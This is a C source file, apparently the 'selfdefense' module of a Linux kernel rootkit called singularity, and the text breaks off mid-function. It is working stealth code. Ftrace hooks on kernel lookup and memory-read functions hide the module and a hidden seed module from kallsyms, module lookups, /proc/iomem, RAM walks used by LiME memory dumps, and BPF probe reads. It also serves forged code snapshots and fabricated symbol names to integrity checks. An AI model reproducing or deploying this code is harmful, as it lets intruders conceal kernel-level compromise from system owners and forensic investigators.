/*
Initial and poop version of singularity selfdefense.c module
*/


#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/selfdefense.h"
#include "../include/hide_module.h"
#include "../include/hiding_stat.h"
#include <linux/net.h>
#include <linux/in.h>

#define PROLOGUE_SNAP  64
#define MAX_SNAPS      512

struct sd_snap {
    unsigned long addr;
    char          name[KSYM_NAME_LEN];   /* v8.6 (SD-7): plausible symbolication */
    u8            bytes[PROLOGUE_SNAP];
};

static struct sd_snap snaps[MAX_SNAPS];
static int            nsnaps = 0;
static DEFINE_SPINLOCK(sd_lock);

/* v6 F3.1: module text range for nch_self() — replaces within_module()
 * (which goes through mod_tree; we want mod_tree removal later without
 * breaking our own hooks). Filled once at selfdefense_init. */
/* One range PER SECTION, never a single min..max span. The sections are not
 * contiguous, so a span from the lowest base to the highest end swallows
 * every module allocated in between. Measured on VM 112: with this module
 * armed, a test module could not resolve its OWN address through
 * __module_text_address() — it fell inside our span — and
 * module_address_lookup() returned NULL for the unrelated tls module. */
/* 16: six mod_mem sections per module on 6.4+ (TEXT/DATA/RODATA/BSS/
 * INIT_TEXT/INIT_DATA), plus the hidden stage-1 seed module's sections and
 * slack for split allocations on other layouts. */
#define NCH_SELF_RANGES 16
static unsigned long nch_rng_lo[NCH_SELF_RANGES];
static unsigned long nch_rng_hi[NCH_SELF_RANGES];
static int nch_nrng;
bool notrace nch_self(unsigned long addr)
{
    int i, n = READ_ONCE(nch_nrng);

    if (n > NCH_SELF_RANGES)
        n = NCH_SELF_RANGES;
    for (i = 0; i < n; i++) {
        if (addr >= READ_ONCE(nch_rng_lo[i]) &&
            addr < READ_ONCE(nch_rng_hi[i]))
            return true;
    }
    return false;
}

/* Range variant used by the BPF probe-read helper hooks: a helper call may
 * start just before our module/task range and read across the boundary, so
 * checking only the first byte is not sufficient. */
notrace bool nch_self_range(const void *addr, size_t len)
{
    unsigned long start = (unsigned long)addr;
    unsigned long end;
    int i, n;

    if (!start || !len)
        return false;
    if (len > ~0UL - start)
        return true;
    end = start + len;
    n = READ_ONCE(nch_nrng);
    if (n > NCH_SELF_RANGES)
        n = NCH_SELF_RANGES;
    for (i = 0; i < n; i++) {
        unsigned long lo = READ_ONCE(nch_rng_lo[i]);
        unsigned long hi = READ_ONCE(nch_rng_hi[i]);

        if (start < hi && end > lo)
            return true;
    }
    return false;
}
static notrace void nch_add_range(unsigned long b, unsigned long z)
{
    int i, n;
    if (!b || !z)
        return;
    n = READ_ONCE(nch_nrng);
    if (n > NCH_SELF_RANGES)
        n = NCH_SELF_RANGES;
    /* Merge OVERLAPPING ranges only. Adjacent-but-disjoint allocations
     * (another module placed right after ours in the execmem region, as
     * observed on 6.12: the observer module landed next to our BSS and
     * every module_address_lookup then answered NULL for it, C22) must
     * NOT be swallowed: a merged range would make nch_self() claim the
     * neighbour's text and hide a live unrelated module. Overlap test is
     * strict: b < hi && b+z > lo (touching endpoints are not overlap). */
    for (i = 0; i < n; i++) {
        unsigned long lo = READ_ONCE(nch_rng_lo[i]);
        unsigned long hi = READ_ONCE(nch_rng_hi[i]);

        if (b < hi && b + z > lo) {
            if (b < lo)
                WRITE_ONCE(nch_rng_lo[i], b);
            if (b + z > hi)
                WRITE_ONCE(nch_rng_hi[i], b + z);
            return;
        }
    }
    if (n < NCH_SELF_RANGES) {
        WRITE_ONCE(nch_rng_lo[n], b);
        WRITE_ONCE(nch_rng_hi[n], b + z);
        smp_wmb();
        WRITE_ONCE(nch_nrng, n + 1);
    }
}

/* v6 F3.1: call this FIRST in module init — before any ftrace hook is
 * installed — so nch_self() is correct from the very first hook tick. */
notrace void sd_init_self_range(void)
{
    /* v7 audit fix: nch_self() replaced within_module(), which covered
     * EVERY module section. Restricting the range to MOD_TEXT only made
     * data/bss/rodata addresses fall through: __module_address (via our
     * own hook) and copy_from_kernel_nofault answered with the REAL
     * module/bytes for those addresses — a direct leak of the hidden
     * module. Cover all sections instead. */
#if defined(NCH_HAVE_MOD_MEM)
    {
        enum mod_mem_type s;
        /* Skip init-class sections: the kernel frees them once module init
         * returns (mod_mem_type_is_init) and later module_alloc() can reuse
         * the VA range for another module. Keeping them in nch_self() made
         * sd_caller_is_self() skip write-sink redaction for that unrelated
         * module (6.12 C22 flake: kernel_write returned module code). */
        for (s = 0; s < MOD_MEM_NUM_TYPES; s++) {
            if (mod_mem_type_is_init(s))
                continue;
            nch_add_range((unsigned long)THIS_MODULE->mem[s].base,
                          (unsigned long)THIS_MODULE->mem[s].size);
        }
    }
#else
    nch_add_range(NCH_TEXT_BASE(THIS_MODULE),
                  (unsigned long)NCH_TEXT_SIZE(THIS_MODULE));
#endif
}

notrace void sd_protect_symbol(const char *symname)
{
    unsigned long addr = (unsigned long)resolve_sym(symname);
    if (addr)
        sd_protect_addr_named(addr, symname);
}

notrace void sd_protect_addr_named(unsigned long addr, const char *name)
{
    unsigned long flags;
    struct sd_snap *s;
    int i;

    if (!addr)
        return;

    spin_lock_irqsave(&sd_lock, flags);
    for (i = 0; i < nsnaps; i++) {
        if (snaps[i].addr == addr) {
            spin_unlock_irqrestore(&sd_lock, flags);
            return;
        }
    }
    if (nsnaps >= MAX_SNAPS) {
        spin_unlock_irqrestore(&sd_lock, flags);
        return;
    }
    s = &snaps[nsnaps++];
    s->addr = addr;
    if (name)
        strscpy(s->name, name, KSYM_NAME_LEN);
    else
        s->name[0] = '\0';
    memcpy(s->bytes, (const void *)addr, PROLOGUE_SNAP);
    spin_unlock_irqrestore(&sd_lock, flags);
}

notrace void sd_protect_addr(unsigned long addr)
{
    sd_protect_addr_named(addr, NULL);
}

/* v8.6 (MP-3/F14): exact-match query — is this symbol name one we hook?
 * Replaces the old substring filters ('hook', 'taint', 'constprop') that
 * deleted LEGIT symbols and made /proc/kallsyms diffable against
 * System.map. */
notrace bool sd_is_hooked_symbol(const char *name)
{
    int i;

    if (!name || !name[0])
        return false;

    /* v8.6 perf fix: snaps are append-only during init, read-only after.
     * Lock-free scan — this runs per-token from the read filter; the
     * spinlock version soft-locked the box on large dmesg reads (the
     * C10 battery reads the whole ring buffer through the filter). */
    for (i = 0; i < READ_ONCE(nsnaps); i++) {
        if (snaps[i].name[0] && strcmp(snaps[i].name, name) == 0)
            return true;
    }
    return false;
}

static notrace const u8 *sd_find_snap(unsigned long addr, size_t size)
{
    int i;
    for (i = 0; i < nsnaps; i++) {
        if (addr >= snaps[i].addr &&
            (addr + size) <= (snaps[i].addr + PROLOGUE_SNAP))
            return snaps[i].bytes + (addr - snaps[i].addr);
    }
    return NULL;
}

static int (*orig_register_kprobe)(struct kprobe *p);

static notrace int hook_register_kprobe(struct kprobe *p)
{
    int ret;
    const char *saved;

    if (!p)
        return orig_register_kprobe(p);

    if (nch_self((unsigned long)__builtin_return_address(0))) {
        saved          = p->symbol_name;
        p->symbol_name = NULL;
        ret = orig_register_kprobe(p);
        p->symbol_name = saved;
        return ret;
    }

    return orig_register_kprobe(p);
}

/* ftrace API compat shims (ftrace_regs, FTRACE_OPS_FL_RECURSION) are
 * provided by ftrace_helper.h, included via core.h. */

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_ops kprobe_hook_ops = {
    .func  = NULL,
    .flags = FTRACE_OPS_FL_SAVE_REGS |
             FTRACE_OPS_FL_RECURSION |
             FTRACE_OPS_FL_IPMODIFY,
};

static void notrace kprobe_ftrace_thunk(unsigned long ip,
                                        unsigned long parent_ip,
                                        struct ftrace_ops *ops,
                                        struct pt_regs *regs)
{
    if (!nch_self(parent_ip))
        nch_set_ip(regs, (unsigned long)hook_register_kprobe);
}

static bool sd_bootstrap_installed;

notrace int sd_bootstrap_kprobe_hook(void)
{
    unsigned long addr = (unsigned long)&register_kprobe;
    int err;

    orig_register_kprobe = (int (*)(struct kprobe *))addr;

    /* Snapshot BEFORE ftrace patches the fentry site — resolve_sym()
     * cannot be used here (it registers a kprobe through this very
     * function while our hook is half-installed). */
    sd_protect_addr(addr);

    kprobe_hook_ops.func = (ftrace_func_t)kprobe_ftrace_thunk;

    err = ftrace_set_filter_ip(&kprobe_hook_ops, addr, 0, 0);
    if (err)
        return err;

    err = register_ftrace_function(&kprobe_hook_ops);
    if (err) {
        ftrace_set_filter_ip(&kprobe_hook_ops, addr, 1, 0);
        return err;
    }

    sd_bootstrap_installed = true;
    return 0;
}

notrace void sd_bootstrap_kprobe_unhook(void)
{
    unsigned long addr = (unsigned long)&register_kprobe;

    /* The hook() failure path ("bootstrap hook skip (IPMODIFY unavail)")
     * leaves the ops unregistered; unregistering it anyway trips
     * FTRACE_WARN_ON in __unregister_ftrace_function (measured on the
     * 5.10.262 guest: WARNING ftrace.c:349 twice, 2.6s apart, at the
     * init-err exit). Skip when never installed. */
    if (!sd_bootstrap_installed)
        return;
    sd_bootstrap_installed = false;
    unregister_ftrace_function(&kprobe_hook_ops);
    ftrace_set_filter_ip(&kprobe_hook_ops, addr, 1, 0);
}
#endif


static long (*orig_copy_from_kernel_nofault)(void *dst, const void *src,
                                              size_t size);

/* v8.6 (F1/SD-2): ftrace's own rec transitions (ftrace_verify_code /
 * ftrace_replace_code under ftrace_arch_code_modify_prepare/postpare)
 * hold text_mutex while reading the site via copy_from_kernel_nofault.
 * Serving our stale pre-patch snapshot during those reads makes memcmp
 * fail -> ftrace_bug -> ftrace_kill host-wide (also the rmmod path:
 * nch_exit unregisters ~150 hooks while this hook is still live).
 * Discriminate by the mutex: locked => ftrace is mid-transition =>
 * serve CURRENT bytes. One atomic read, no stack walking. */
static struct mutex *sd_text_mutex = NULL;

static notrace long hook_copy_from_kernel_nofault(void *dst, const void *src,
                                                   size_t size)
{
    unsigned long addr = (unsigned long)src;
    const u8 *snap;

    /* v8.6 (F1/SD-2): ftrace mid-transition — serve current bytes so
     * ftrace_verify_code memcmps against reality, not our stale
     * snapshot. mutex_is_locked is a single atomic read. */
    if (sd_text_mutex && mutex_is_locked(sd_text_mutex))
        return orig_copy_from_kernel_nofault(dst, src, size);


    if (nch_self(addr)) {
        snap = sd_find_snap(addr, size);
        if (snap && dst) { memcpy(dst, snap, size); return 0; }
        /* No snapshot for this in-module address. 0x90 is only correct for a
         * prologue we NOP-hid; ftrace verifies its OWN call sites (the 5-byte
         * mcount/fentry at arbitrary offsets, which we never snapshot) against
         * the real bytes. A wrong answer fails ftrace_verify_code() ->
         * ftrace_bug() -> FTRACE_WARN_ON_ONCE -> ftrace_kill(): the whole
         * host's ftrace dies (taint 512, set_ftrace_filter and
         * available_filter_functions then return -ENODEV) and every later
         * hook registration fails. Serve the real bytes instead. */
        return orig_copy_from_kernel_nofault(dst, src, size);
    }

    snap = sd_find_snap(addr, size);
    if (snap && dst) {
        memcpy(dst, snap, size);
        return 0;
    }

    return orig_copy_from_kernel_nofault(dst, src, size);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(6,8,0)
typedef int (*ksym_cb_t)(void *data, const char *name, unsigned long addr);
static int (*orig_kallsyms_on_each_symbol)(ksym_cb_t fn, void *data);

struct sd_filter { ksym_cb_t fn; void *data; };

static notrace int sd_ksym_cb(void *data, const char *name, unsigned long addr)
{
    struct sd_filter *f = data;
    if (nch_self(addr))
        return 0;
    /* .init.text/.exit.text sections are freed after module init completes;
     * their addresses then fall outside nch_self() range but the names
     * remain in kallsyms. Filter by name prefix for our own init/exit.
     * Note: release-strip's --strip-unneeded removes these locals, so in
     * shipped .ko files this guard does not fire (rebuild-specific). */
    if (name && (strncmp(name, "nch_init", 8) == 0 ||
                 strncmp(name, "nch_exit", 8) == 0))
        return 0;
    return f->fn(f->data, name, addr);
}

static notrace int hook_kallsyms_on_each_symbol(ksym_cb_t fn, void *data)
{
    struct sd_filter f = { .fn = fn, .data = data };
    return orig_kallsyms_on_each_symbol(sd_ksym_cb, &f);
}
#else
/* <6.8: kallsyms_on_each_symbol callback includes struct module *mod.
 * Forwarding it with the 6.8+ 3-arg wrapper shifted addr into mod and
 * left the caller's addr garbage (5.4 LKRG resolved kallsyms_lookup_name
 * to 7 and oopsed). */
typedef int (*ksym_cb_t)(void *data, const char *name,
                         struct module *mod, unsigned long addr);
static int (*orig_kallsyms_on_each_symbol)(ksym_cb_t fn, void *data);

struct sd_filter { ksym_cb_t fn; void *data; };

static notrace int sd_ksym_cb(void *data, const char *name,
                              struct module *mod, unsigned long addr)
{
    struct sd_filter *f = data;
    if (nch_self(addr))
        return 0;
    if (name && (strncmp(name, "nch_init", 8) == 0 ||
                 strncmp(name, "nch_exit", 8) == 0))
        return 0;
    return f->fn(f->data, name, mod, addr);
}

static notrace int hook_kallsyms_on_each_symbol(ksym_cb_t fn, void *data)
{
    struct sd_filter f = { .fn = fn, .data = data };
    return orig_kallsyms_on_each_symbol(sd_ksym_cb, &f);
}
#endif

static struct module *(*orig_module_address)(unsigned long addr);

static notrace struct module *hook_module_address(unsigned long addr)
{
    /* Ask the real lookup FIRST: if it resolves a live module that is not
     * ours, that module must win over our range check. On 6.12 execmem a
     * neighbour module (the C22 observer) can land adjacent to our BSS and
     * an over-wide self range would otherwise claim its text and answer
     * NULL for every one of its lookups (measured: mal(self)=<null>,
     * matrix run 50470270403 cell 9, while the identical code passed the
     * same cell in the previous run — layout lottery, so the deny must be
     * provably scoped). Our own module is OFF mod_tree (mod_tree_hide), so
     * orig never returns THIS_MODULE for our text — the nch_self() deny
     * below stays the only path that hides us. */
    struct module *m = orig_module_address(addr);

    if (m && m != THIS_MODULE)
        return m;

    if (nch_self(addr))
        return NULL;

    return m;
}

/* v6.11: tracefs integrity. t_show() -> print_rec() -> kallsyms_lookup()
 * for OUR ips fails twice: we are off the module list (so
 * __module_address returns NULL by our own hook) AND core kallsyms has
 * no entry. print_rec() then returns -1, and seq_file aborts the whole
 * enabled_functions dump → "empty file" + WARN_ON_ONCE in t_show.
 * Answer with a neutral, plausible symbol name instead of NULL. */
static const char *(*orig_kallsyms_lookup)(unsigned long addr,
                                          unsigned long *symbolsize,
                                          unsigned long *offset,
                                          char **modname, char *namebuf);

static notrace const char *
hook_kallsyms_lookup(unsigned long addr, unsigned long *symbolsize,
                     unsigned long *offset, char **modname, char *namebuf)
{
    /* Neighbour rule FIRST (same as hook_module_address): if the real
     * lookup resolves a symbol, serve it even when an over-wide self
     * range claims the address — a fabricated kernel_helper name for a
     * live neighbour's symbol is a fabrication oracle. Our own text has
     * no core-kallsyms entry and is off mod_tree, so orig answers NULL
     * for every genuinely-self address and the plausible fill below
     * still runs for it. */
    {
        const char *real = orig_kallsyms_lookup(addr, symbolsize, offset,
                                                modname, namebuf);
        if (real && real[0])
            return real;
    }
    if (nch_self(addr)) {
        /* Find the closest snap entry to compute a plausible offset.
         * snap[] holds pre-hook function entry points. */
        unsigned long best_base = 0;
        int i;
        for (i = 0; i < nsnaps; i++) {
            if (snaps[i].addr <= addr && snaps[i].addr > best_base)
                best_base = snaps[i].addr;
        }
        if (symbolsize)
            *symbolsize = 128;   /* plausible func size, not uniform PAGE_SIZE */
        if (offset) {
            unsigned long o = best_base ? (addr - best_base)
                                        : (addr & (PAGE_SIZE - 1));
            /* v8.6 fix: keep offset < symbolsize — an offset beyond the
             * reported size produced absurd 'name+0x549f047/0x80'
             * symbolication in every oops dump line. */
            *offset = o < 128 ? o : (o & 127);
        }
        if (modname)
            *modname = NULL;
        /* v8.6 (SD-7): the constant 'kernel_helper' + uniform PAGE_SIZE
         * was a confirmable fabrication oracle (name absent from any
         * symbol table). Serve the REAL function name of the nearest
         * snapshotted entry — a name that exists in kallsyms — with a
         * plausible offset. */
        if (best_base && nsnaps > 0) {
            int bi = -1, i2;
            for (i2 = 0; i2 < nsnaps; i2++) {
                if (snaps[i2].addr == best_base) { bi = i2; break; }
            }
            if (bi >= 0 && snaps[bi].name[0])
                strscpy(namebuf, snaps[bi].name, KSYM_NAME_LEN);
            else
                strscpy(namebuf, "kernel_helper", KSYM_NAME_LEN);
        } else {
            strscpy(namebuf, "kernel_helper", KSYM_NAME_LEN);
        }
        return namebuf;
    }
    return NULL;
}

static struct module *(*orig_find_module)(const char *name);

static notrace struct module *hook_find_module(const char *name)
{
    /* v7 audit fix: this hook used to NULL our own name unconditionally,
     * which broke delete_module(): the unhide hook re-adds our list entry,
     * then the kernel's find_module("net_core_helper") hits this hook and
     * gets NULL -> -ENOENT -> the module can never be unloaded. Only mask
     * ourselves while actually hidden. */
    if (name && strcmp(name, KBUILD_MODNAME) == 0 && module_is_hidden())
        return NULL;
    return orig_find_module(name);
}

static notrace void sd_module_phys_range(unsigned long *phys_start,
                                          unsigned long *phys_end)
{
    unsigned long va, size;
    struct page *pg;

    /* v7 audit fix: same full-section coverage as sd_init_self_range().
     * TEXT-only left our .data/.bss physical pages visible to RAM-walk
     * (LiME-style) and /proc/iomem filters. */
#if defined(NCH_HAVE_MOD_MEM)
    {
        enum mod_mem_type s;
        unsigned long lo = ~0UL, hi = 0;
        for (s = 0; s < MOD_MEM_NUM_TYPES; s++) {
            unsigned long b = (unsigned long)THIS_MODULE->mem[s].base;
            unsigned long z = (unsigned long)THIS_MODULE->mem[s].size;
            if (!b || !z || mod_mem_type_is_init(s))
                continue;
            if (b < lo)
                lo = b;
            if (b + z > hi)
                hi = b + z;
        }
        va = lo;
        size = (hi > lo) ? (hi - lo) : 0;
    }
#elif defined(NCH_HAVE_CORE_LAYOUT)
    va   = (unsigned long)THIS_MODULE->core_layout.base;
    size = THIS_MODULE->core_layout.size;
#else
    /* vanilla <4.5 without backport (CentOS 7, RHEL 3.10) */
    va   = (unsigned long)THIS_MODULE->module_core;
    size = THIS_MODULE->core_size;
#endif

    if (!va || !size) {
        *phys_start = 0;
        *phys_end   = 0;
        return;
    }

    pg = vmalloc_to_page((void *)va);
    *phys_start = pg ? page_to_phys(pg) : 0;

    pg = vmalloc_to_page((void *)(va + size - 1));
    *phys_end = pg ? (page_to_phys(pg) + PAGE_SIZE - 1) : 0;
}

typedef int (*walk_ram_cb_t)(u64, u64, void *);
static int (*orig_walk_system_ram_res)(u64 start, u64 end, void *arg,
                                       walk_ram_cb_t func);

struct sd_walk_ctx { walk_ram_cb_t real_cb; void *real_arg; };

static notrace int sd_walk_filter(u64 start, u64 end, void *arg)
{
    struct sd_walk_ctx *ctx   = arg;
    unsigned long mod_start = 0, mod_end = 0;

    sd_module_phys_range(&mod_start, &mod_end);

    if (!mod_end || end < mod_start || start > mod_end)
        return ctx->real_cb(start, end, ctx->real_arg);

    if (start < mod_start)
        ctx->real_cb(start, (u64)mod_start - 1, ctx->real_arg);

    if (end > mod_end)
        ctx->real_cb((u64)mod_end + 1, end, ctx->real_arg);

    return 0;
}

static notrace int hook_walk_system_ram_res(u64 start, u64 end, void *arg,
                                             walk_ram_cb_t func)
{
    struct sd_walk_ctx ctx = { .real_cb = func, .real_arg = arg };
    return orig_walk_system_ram_res(start, end, &ctx, sd_walk_filter);
}

typedef int (*walk_iomem_cb_t)(struct resource *, void *);
static int (*orig_walk_iomem_res_desc)(unsigned long desc, unsigned long flags,
                                        u64 start, u64 end, void *arg,
                                        walk_iomem_cb_t func);

struct sd_iomem_ctx { walk_iomem_cb_t real_cb; void *real_arg; };

static notrace int sd_iomem_filter(struct resource *res, void *arg)
{
    struct sd_iomem_ctx *ctx = arg;
    unsigned long mod_start = 0, mod_end = 0;

    if (!res) return 0;

    /* Never drop or rename the coarse "System RAM" resource: module pages
     * are inside it, and /proc/iomem showing a missing/Reserved System RAM
     * block is a far louder tamper oracle than the generic range itself.
     * Module-specific hiding is done at the page/read layers. */
    if (res->name && strcmp(res->name, "System RAM") == 0)
        return ctx->real_cb(res, ctx->real_arg);

    sd_module_phys_range(&mod_start, &mod_end);

    if (!mod_end ||
        (u64)res->end < mod_start || (u64)res->start > mod_end)
        return ctx->real_cb(res, ctx->real_arg);

    return 0;
}

static notrace int hook_walk_iomem_res_desc(unsigned long desc,
                                             unsigned long flags,
                                             u64 start, u64 end,
                                             void *arg,
                                             walk_iomem_cb_t func)
{
    struct sd_iomem_ctx ctx = { .real_cb = func, .real_arg = arg };
    return orig_walk_iomem_res_desc(desc, flags, start, end,
                                    &ctx, sd_iomem_filter);
}

#define SD_MAX_MOD_PAGES 4096
static unsigned long sd_mod_phys_pages[SD_MAX_MOD_PAGES];
static int           sd_mod_phys_count = 0;

static void sd_init_mod_pages(void)
{
    unsigned long va, size, offset;
    struct page *pg;

    sd_mod_phys_count = 0;

#if LINUX_VERSION_CODE >= KERNEL_VERSION(6,4,0)
    {
        enum mod_mem_type s;
        for (s = 0; s < MOD_MEM_NUM_TYPES; s++) {
            va   = (unsigned long)THIS_MODULE->mem[s].base;
            size = THIS_MODULE->mem[s].size;
            /* Init pages are freed after module init and may be handed to
             * unrelated allocations; a stale phys entry would make
             * copy_mc/copy_page zero those pages in a LiME scan. */
            if (!va || !size || mod_mem_type_is_init(s))
                continue;
            for (offset = 0; offset < size &&
                 sd_mod_phys_count < SD_MAX_MOD_PAGES; offset += PAGE_SIZE) {
                pg = vmalloc_to_page((void *)(va + offset));
                if (pg)
                    sd_mod_phys_pages[sd_mod_phys_count++] =
                        page_to_phys(pg) & PAGE_MASK;
            }
        }
    }
#elif defined(NCH_HAVE_CORE_LAYOUT)
    va   = (unsigned long)THIS_MODULE->core_layout.base;
    size = THIS_MODULE->core_layout.size;
    for (offset = 0; offset < size && sd_mod_phys_count < SD_MAX_MOD_PAGES;
         offset += PAGE_SIZE) {
        pg = vmalloc_to_page((void *)(va + offset));
        if (pg)
            sd_mod_phys_pages[sd_mod_phys_count++] = page_to_phys(pg) & PAGE_MASK;
    }
#else
    /* vanilla <4.5 without backport (CentOS 7, RHEL 3.10) */
    va   = (unsigned long)THIS_MODULE->module_core;
    size = THIS_MODULE->core_size;
    for (offset = 0; offset < size && sd_mod_phys_count < SD_MAX_MOD_PAGES;
         offset += PAGE_SIZE) {
        pg = vmalloc_to_page((void *)(va + offset));
        if (pg)
            sd_mod_phys_pages[sd_mod_phys_count++] = page_to_phys(pg) & PAGE_MASK;
    }
#endif
}

static notrace bool sd_is_mod_page(unsigned long phys)
{
    int i;
    phys &= PAGE_MASK;
    for (i = 0; i < sd_mod_phys_count; i++)
        if (sd_mod_phys_pages[i] == phys)
            return true;
    return false;
}

static notrace unsigned long sd_va_phys(const void *va)
{
    if (virt_addr_valid(va))
        return virt_to_phys(va) & PAGE_MASK;
    {
        struct page *pg = vmalloc_to_page(va);
        return pg ? (page_to_phys(pg) & PAGE_MASK) : 0;
    }
}

/* Dynamic ftrace trampolines (>=5.10) live in module_alloc pages outside our
 * module's mem[] sections. They are module-owned code pages, so register the
 * WHOLE page in sd_mod_phys: copy_mc/copy_page/write-sink redaction then
 * zero it completely, and it never consumes a partial-range slot. */
notrace void sd_register_mod_pages(const void *va, size_t size)
{
    unsigned long addr = (unsigned long)va & PAGE_MASK;
    unsigned long end  = (unsigned long)va + size;
    int i;

    while (addr < end) {
        unsigned long phys = sd_va_phys((void *)addr);
        if (phys) {
            for (i = 0; i < sd_mod_phys_count; i++)
                if (sd_mod_phys_pages[i] == phys)
                    break;
            if (i == sd_mod_phys_count &&
                sd_mod_phys_count < SD_MAX_MOD_PAGES)
                sd_mod_phys_pages[sd_mod_phys_count++] = phys;
        }
        addr += PAGE_SIZE;
    }
}

/* Register the hidden stage-1 seed module's non-init sections so every
 * hidden-range consumer (vmallocinfo/kcore filters, BPF probe-read hooks,
 * LiME page redaction, kallsyms/module lookup) covers it too.  Called from
 * hide_module.c when stage-2 adopts the seed after chainload. */
notrace void sd_register_foreign_module(struct module *mod)
{
    if (!mod || mod == THIS_MODULE)
        return;
#if defined(NCH_HAVE_MOD_MEM)
    {
        enum mod_mem_type s;

        for (s = 0; s < MOD_MEM_NUM_TYPES; s++) {
            if (mod_mem_type_is_init(s))
                continue;
            if (mod->mem[s].base && mod->mem[s].size) {
                nch_add_range((unsigned long)mod->mem[s].base,
                              (unsigned long)mod->mem[s].size);
                sd_register_mod_pages(mod->mem[s].base, mod->mem[s].size);
            }
        }
    }
#elif defined(NCH_HAVE_CORE_LAYOUT)
    if (mod->core_layout.base && mod->core_layout.size) {
        nch_add_range((unsigned long)mod->core_layout.base,
                      (unsigned long)mod->core_layout.size);
        sd_register_mod_pages(mod->core_layout.base, mod->core_layout.size);
    }
#else
    if (mod->module_core && mod->core_size) {
        nch_add_range((unsigned long)mod->module_core,
                      (unsigned long)mod->core_size);
        sd_register_mod_pages(mod->module_core, mod->core_size);
    }
#endif
}

notrace void sd_unregister_mod_pages(const void *va, size_t size)
{
    unsigned long addr = (unsigned long)va & PAGE_MASK;
    unsigned long end  = (unsigned long)va + size;
    int i;

    while (addr < end) {
        unsigned long phys = sd_va_phys((void *)addr);
        if (phys) {
            for (i = 0; i < sd_mod_phys_count; i++) {
                if (sd_mod_phys_pages[i] != phys)
                    continue;
                sd_mod_phys_pages[i] =
                    sd_mod_phys_pages[sd_mod_phys_count - 1];
                sd_mod_phys_count--;
                break;
            }
        }
        addr += PAGE_SIZE;
    }
}

static char sd_zero_page[PAGE_SIZE] __attribute__((aligned(PAGE_SIZE)));

/* Scratch-page pool for partial-range redaction. A hook entry handler
 * returns a pointer to a redacted copy that the hooked function reads after
 * the handler returns; a shared buffer raced under concurrent LiME readers
 * (C22: two concurrent kernel_write streams corrupted each other). Each call
 * claims a pool page in the kretprobe entry handler and releases it when the
 * hooked function returns, so the buffer stays owned until the copy has
 * completed. Pool exhaustion falls back to the zero page (over-redacts but
 * never leaks). */
#define SD_WPOOL_PAGES 64
static char sd_wpool[SD_WPOOL_PAGES][PAGE_SIZE] __attribute__((aligned(PAGE_SIZE)));
static u64 sd_wpool_bm;
static DEFINE_SPINLOCK(sd_pool_lock);

/* Write-sink buffers can span more than one page (kernel_write/vfs_write of a
 * direct-map buffer crossing a page boundary). Keep a small multi-page pool
 * separate from the single-page read pool; each slot is virtually contiguous
 * and is released by the same kretprobe ret handler. */
#define SD_WPOOL_WRITE_SLOTS 8
#define SD_WPOOL_WRITE_PAGES 8
#define SD_WRITE_SLOT_BASE 1000
static char sd_wpool_write[SD_WPOOL_WRITE_SLOTS][SD_WPOOL_WRITE_PAGES * PAGE_SIZE]
                        __attribute__((aligned(PAGE_SIZE)));
static unsigned long sd_wpool_write_bm;
static DEFINE_SPINLOCK(sd_wpool_write_lock);

static notrace int sd_pool_alloc(void)
{
    unsigned long flags;
    int i, ret = -1;

    spin_lock_irqsave(&sd_pool_lock, flags);
    for (i = 0; i < SD_WPOOL_PAGES; i++) {
        if (!(sd_wpool_bm & (1ULL << i))) {
            sd_wpool_bm |= (1ULL << i);
            ret = i;
            break;
        }
    }
    spin_unlock_irqrestore(&sd_pool_lock, flags);
    return ret;
}

static notrace void sd_pool_free(int idx)
{
    unsigned long flags;

    if (idx < 0 || idx >= SD_WPOOL_PAGES)
        return;
    spin_lock_irqsave(&sd_pool_lock, flags);
    sd_wpool_bm &= ~(1ULL << idx);
    spin_unlock_irqrestore(&sd_pool_lock, flags);
}

static notrace int sd_wpool_write_alloc(void)
{
    unsigned long flags;
    int i, ret = -1;

    spin_lock_irqsave(&sd_wpool_write_lock, flags);
    for (i = 0; i < SD_WPOOL_WRITE_SLOTS; i++) {
        if (!(sd_wpool_write_bm & (1UL << i))) {
            sd_wpool_write_bm |= (1UL << i);
            ret = i;
            break;
        }
    }
    spin_unlock_irqrestore(&sd_wpool_write_lock, flags);
    return ret;
}

static notrace void sd_wpool_write_free(int idx)
{
    unsigned long flags;

    if (idx < 0 || idx >= SD_WPOOL_WRITE_SLOTS)
        return;
    spin_lock_irqsave(&sd_wpool_write_lock, flags);
    sd_wpool_write_bm &= ~(1UL << idx);
    spin_unlock_irqrestore(&sd_wpool_write_lock, flags);
}

static notrace void sd_pool_release(int slot)
{
    if (slot >= SD_WRITE_SLOT_BASE)
        sd_wpool_write_free(slot - SD_WRITE_SLOT_BASE);
    else
        sd_pool_free(slot);
}

#define SD_MAX_PARTIAL 768
struct sd_partial_entry {
    unsigned long phys;
    unsigned long off;
    unsigned long len;
    int           owner_pid;    /* 0 = ownerless (never pruned) */
    u64           owner_start;
};
static struct sd_partial_entry sd_partial[SD_MAX_PARTIAL];
static int sd_partial_count = 0;
static DEFINE_SPINLOCK(sd_pages_lock);

/* VA ranges of hidden task_structs for BPF helper redaction.  Entries are
 * append-only and never compacted: a BPF helper may run in NMI context, so
 * the lookup must not take a spinlock.  A stale entry can only over-redact
 * a recycled task_struct address; it never exposes a hidden task. */
#define SD_MAX_TASK_VA 1024
struct sd_task_va_entry {
    unsigned long start;
    unsigned long end;
};
static struct sd_task_va_entry sd_task_vas[SD_MAX_TASK_VA];
static int sd_task_va_count;

static notrace void sd_add_task_va_locked(unsigned long start,
                                          unsigned long end)
{
    int i, n = sd_task_va_count;

    if (!start || end <= start)
        return;
    for (i = 0; i < n; i++) {
        if (start >= sd_task_vas[i].start &&
            end <= sd_task_vas[i].end)
            return;
    }
    if (n >= SD_MAX_TASK_VA)
        return;
    sd_task_vas[n].start = start;
    sd_task_vas[n].end = end;
    smp_wmb();
    WRITE_ONCE(sd_task_va_count, n + 1);
}

notrace bool sd_hidden_task_range(const void *addr, size_t len)
{
    unsigned long start = (unsigned long)addr;
    unsigned long end;
    int i, n;

    if (!start || !len)
        return false;
    if (len > ~0UL - start)
        return true;
    end = start + len;
    n = READ_ONCE(sd_task_va_count);
    if (n > SD_MAX_TASK_VA)
        n = SD_MAX_TASK_VA;
    smp_rmb();
    for (i = 0; i < n; i++) {
        unsigned long lo = READ_ONCE(sd_task_vas[i].start);
        unsigned long hi = READ_ONCE(sd_task_vas[i].end);

        if (start < hi && end > lo)
            return true;
    }
    return false;
}

notrace bool sd_hidden_range(const void *addr, size_t len)
{
    if (!addr || !len)
        return false;
